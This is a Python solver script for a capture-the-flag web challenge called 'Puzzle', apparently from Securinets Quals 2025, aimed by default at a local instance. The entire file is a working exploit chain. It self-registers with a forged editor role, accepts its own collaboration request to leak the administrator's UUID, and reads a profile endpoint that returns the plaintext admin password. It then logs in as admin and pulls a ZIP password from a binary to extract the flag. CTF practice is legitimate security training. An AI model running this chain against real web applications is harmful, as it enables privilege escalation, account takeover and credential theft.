#!/usr/bin/env python3
"""Local/remote solver for Securinets Quals 2025: Puzzle."""

import argparse
import io
import re
import uuid
import zipfile

import requests


def must(response, what):
    if not response.ok:
        raise RuntimeError(f"{what}: HTTP {response.status_code}: {response.text[:200]}")
    return response


def match(pattern, text, what):
    found = re.search(pattern, text, re.S)
    if not found:
        raise RuntimeError(f"could not find {what}")
    return found.group(1).strip()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", default="http://127.0.0.1:31362", help="Puzzle base URL")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    session = requests.Session()

    # The UI sends role=2, but the server accepts a client-supplied role=1 editor.
    username = f"writer_{uuid.uuid4().hex[:10]}"
    register = must(session.post(f"{base}/confirm-register", data={
        "username": username,
        "email": f"{username}@example.invalid",
        "role": "1",
    }), "editor registration")
    if not register.json().get("success"):
        raise RuntimeError("registration did not create an editor")
    print(f"[+] editor: {username}")

    # Make an outgoing request to the seeded administrator, then accept it ourselves.
    must(session.post(f"{base}/publish", data={
        "title": "notes",
        "content": "one collaborative article",
        "collaborator": "admin",
    }), "create collaboration request")
    collaborations = must(session.get(f"{base}/collaborations"), "load collaborations").text
    request_id = match(
        r'<span class="d-none">\s*([0-9a-f-]{36})\s*</span>\s*<span class="badge',
        collaborations,
        "outgoing request UUID",
    )
    print(f"[+] request: {request_id}")
    must(session.post(f"{base}/collab/accept/{request_id}"), "accept another user's request")

    # The article now has the administrator as collaborator, exposing their UUID.
    home = must(session.get(f"{base}/home"), "load home").text
    article_id = match(r'href="/article/([0-9a-f-]{36})"', home, "article UUID")
    article = must(session.get(f"{base}/article/{article_id}"), "load article").text
    admin_uuid = match(
        r'class="d-none collaborator-uuid">\s*([0-9a-f-]{36})\s*<',
        article,
        "administrator UUID",
    )
    print(f"[+] admin UUID: {admin_uuid}")

    # Editors may query arbitrary profiles, and this endpoint returns plaintext passwords.
    admin = must(session.get(f"{base}/users/{admin_uuid}"), "read administrator profile").json()
    admin_password = admin["password"]
    print("[+] administrator password recovered")

    session.get(f"{base}/logout")
    login = session.post(f"{base}/login", data={
        "username": "admin",
        "password": admin_password,
    }, allow_redirects=False)
    if login.status_code not in (301, 302, 303, 307, 308):
        raise RuntimeError(f"administrator login failed: HTTP {login.status_code}")

    # The administrator-only directory contains a PE file with the ZIP password.
    exe = must(session.get(f"{base}/data/dbconnect.exe"), "download dbconnect.exe").content
    zip_password = match(rb"password = '([^']+)'", exe, "ZIP password")
    archive = must(session.get(f"{base}/data/secrets.zip"), "download secrets.zip").content
    with zipfile.ZipFile(io.BytesIO(archive)) as zf:
        flag = zf.read("data.txt", pwd=zip_password).decode().strip()
    print(f"[+] flag: {flag}")


if __name__ == "__main__":
    main()
